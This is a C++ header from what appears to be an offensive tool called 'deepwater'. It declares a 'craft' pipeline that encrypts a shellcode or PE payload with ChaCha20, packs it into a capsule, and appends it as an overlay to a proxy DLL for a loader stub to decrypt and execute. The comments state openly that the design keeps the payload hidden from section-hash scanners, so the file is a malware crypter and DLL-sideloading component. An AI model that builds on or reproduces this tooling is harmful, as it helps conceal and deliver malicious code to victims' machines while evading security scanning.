// language: C++, file: src/craft.hpp, target: Windows 11, MSVC (C++17)
// deepwater core: payload capsule codec + PE overlay plumbing (Phase 12).
//
// The 'craft' pipeline is the deepwater port of the sideslip loader idea:
// an encrypted, integrity-checked payload carried *outside every PE section*
// as a post-section overlay, located at runtime by a 16-byte trailer.
//
// A capsule is a self-describing blob:
//
//   [magic 'DWCP'][version u32][flags u32][orig_len u32][enc_len u32]
//   [key 32B][nonce 12B][sha256 32B]
//   [ciphertext enc_len bytes]
//
// flags bit0 = deflate-compressed. The ChaCha20 key+nonce are freshly
// generated per craft (random) and travel inside the capsule — they are
// useless without the SHA-256 of the plaintext (also inside), which the
// loader verifies before execution, so a tamper aborts the run.
//
// The PE overlay: append the capsule to the proxy DLL bytes *after* the
// last section's raw data, then append a 16-byte trailer
//   [overlay_offset u64][magic 0x44574F56 'DWOV']
// at EOF. Section-hash scanners never see the ciphertext; the on-disk DLL
// is the size of a small library. deepwater's loader stub reads itself off
// disk, seeks to EOF-16, walks back to the capsule, decrypts, verifies,
// and executes — never touching any PE section.
//
// Pure codec: pack/unpack/append/extract do no IO of their own except where
// the signature says so. Everything is unit-testable on Linux.
#pragma once

#include <cstdint>
#include <string>
#include <vector>

namespace deepwater {

// ---- capsule format constants (frozen) ----
inline constexpr uint32_t kCapsuleMagic   = 0x50435744u; // 'DWCP' LE
inline constexpr uint32_t kCapsuleVersion = 1u;
inline constexpr uint32_t kCapsuleFlagDeflated = 1u;

inline constexpr uint32_t kCapsuleHeaderLen = 96u;  // 5*u32 + key32 + nonce12 + sha32
inline constexpr uint32_t kOverlayTrailerLen = 16u; // u64 offset + u64 magic
inline constexpr uint64_t kOverlayMagic = 0x564F5744ull; // 'DWOV' LE

// ---- ChaCha20 (RFC 8439) ----
// 256-bit key, 12-byte nonce, 64-bit counter, quarter-round stream cipher.
// Self-contained — no OpenSSL, no Windows CryptoAPI. The builder uses this
// to encrypt the payload; the in-DLL stub uses the same algorithm (ported to
// freestanding C) to decrypt it.
struct ChaCha20Ctx {
    uint32_t state[16];
};

void chacha20_init(ChaCha20Ctx& ctx, const uint8_t key[32], const uint8_t nonce[12]);
void chacha20_xor(ChaCha20Ctx& ctx, uint8_t* out, const uint8_t* in, size_t len);
// Convenience: one-shot keystream XOR over a buffer (re-keys per call).
void chacha20_xor(const uint8_t key[32], const uint8_t nonce[12],
                  uint8_t* data, size_t len);

// ---- SHA-256 (FIPS 180-4) ----
struct Sha256Ctx {
    uint32_t h[8];
    uint64_t total_len;
    uint8_t buf[64];
    size_t buf_len;
};

void sha256_init(Sha256Ctx& s);
void sha256_update(Sha256Ctx& s, const uint8_t* data, size_t len);
void sha256_final(Sha256Ctx& s, uint8_t out[32]);
// One-shot helper.
void sha256(const uint8_t* data, size_t len, uint8_t out[32]);

// ---- deflate (zlib RFC 1950 wrapper) ----
// Compress with zlib (raw deflate stream inside a zlib wrapper). Returns
// empty on failure. The decoder side in the loader stub uses a freestanding
// inflate; here in the builder we link the real zlib.
std::vector<uint8_t> zlib_deflate(const uint8_t* data, size_t len);
// Inflate a zlib stream. Returns empty on failure. Used by tests.
std::vector<uint8_t> zlib_inflate(const uint8_t* data, size_t len,
                                  size_t max_out = 64ull * 1024 * 1024);

// ---- capsule pack / unpack ----
struct Capsule {
    uint32_t version = kCapsuleVersion;
    uint32_t flags = 0;          // bit0 = deflated
    uint32_t orig_len = 0;       // plaintext length before any compression
    uint32_t enc_len = 0;        // ciphertext length (== orig_len if not deflated)
    uint8_t key[32] = {0};
    uint8_t nonce[12] = {0};
    uint8_t sha[32] = {0};       // SHA-256 of the plaintext
    std::vector<uint8_t> ciphertext;
};

struct CraftOptions {
    bool deflate = true;         // compress the plaintext before encryption
    bool deterministic_key = false; // tests: use a fixed key/nonce (zeros)
};

struct PackResult {
    bool ok = false;
    std::string error;
    Capsule capsule;
    std::vector<uint8_t> bytes;  // serialized capsule (header + ciphertext)
};

// Build a capsule from a plaintext payload. Generates a random key+nonce
// (unless opts.deterministic_key), optionally deflates, encrypts, computes
// the SHA-256 of the plaintext, and serializes.
PackResult pack_capsule(const std::vector<uint8_t>& plaintext,
                        const CraftOptions& opts);

// Deserialize a capsule from bytes (header + ciphertext). Does not decrypt.
// Returns ok=false on truncated/invalid input.
struct UnpackResult {
    bool ok = false;
    std::string error;
    Capsule capsule;
};
UnpackResult unpack_capsule(const uint8_t* data, size_t len);

// Decrypt + (if flagged) inflate a capsule back to the plaintext. Verifies
// the SHA-256 against capsule.sha. Returns ok=false on tamper or corruption.
struct DecryptResult {
    bool ok = false;
    std::string error;
    std::vector<uint8_t> plaintext;
};
DecryptResult decrypt_capsule(const Capsule& c);

// ---- PE overlay append / extract ----
// Append a serialized capsule to a PE image's bytes as a post-section
// overlay, then write the 16-byte trailer. Returns the new full bytes.
// Fails if the input already carries an overlay (idempotency guard).
struct OverlayAppendResult {
    bool ok = false;
    std::string error;
    std::vector<uint8_t> bytes;     // PE + capsule + trailer
    uint64_t overlay_offset = 0;    // byte offset where the capsule starts
};
OverlayAppendResult append_overlay(const std::vector<uint8_t>& pe_bytes,
                                   const std::vector<uint8_t>& capsule_bytes);

// Locate and extract the capsule bytes (header + ciphertext) from a PE that
// carries an overlay. Returns ok=false if no trailer / no capsule.
struct OverlayExtractResult {
    bool ok = false;
    std::string error;
    std::vector<uint8_t> capsule_bytes;
    uint64_t overlay_offset = 0;
};
OverlayExtractResult extract_overlay(const std::vector<uint8_t>& pe_bytes);

// Returns true if pe_bytes ends with a valid deepwater overlay trailer.
bool has_overlay(const std::vector<uint8_t>& pe_bytes);

// ---- craft top-level (IO) ----
struct CraftCmdOptions {
    std::string proxy_dll;    // built proxy DLL to receive the overlay
    std::string payload;      // raw payload file (shellcode or PE)
    std::string out_path;     // output DLL path (may equal proxy_dll)
    bool deflate = true;
    bool strip_after = false; // not yet used; reserved
};

struct CraftResult {
    bool ok = false;
    std::string error;
    std::vector<std::string> notes;
    uint32_t orig_len = 0;
    uint32_t enc_len = 0;
    uint64_t overlay_offset = 0;
    uint64_t out_size = 0;
};

// Reads proxy_dll + payload, packs a capsule, appends the overlay, writes
// out_path. The proxy DLL's behavior is unchanged — its DllMain still runs
// its own payload hooks; the overlay is consumed only by a deepwater
// loader stub (see runtime/dw_loader.c) that the user links in.
CraftResult craft_dll(const CraftCmdOptions& opts);

} // namespace deepwater
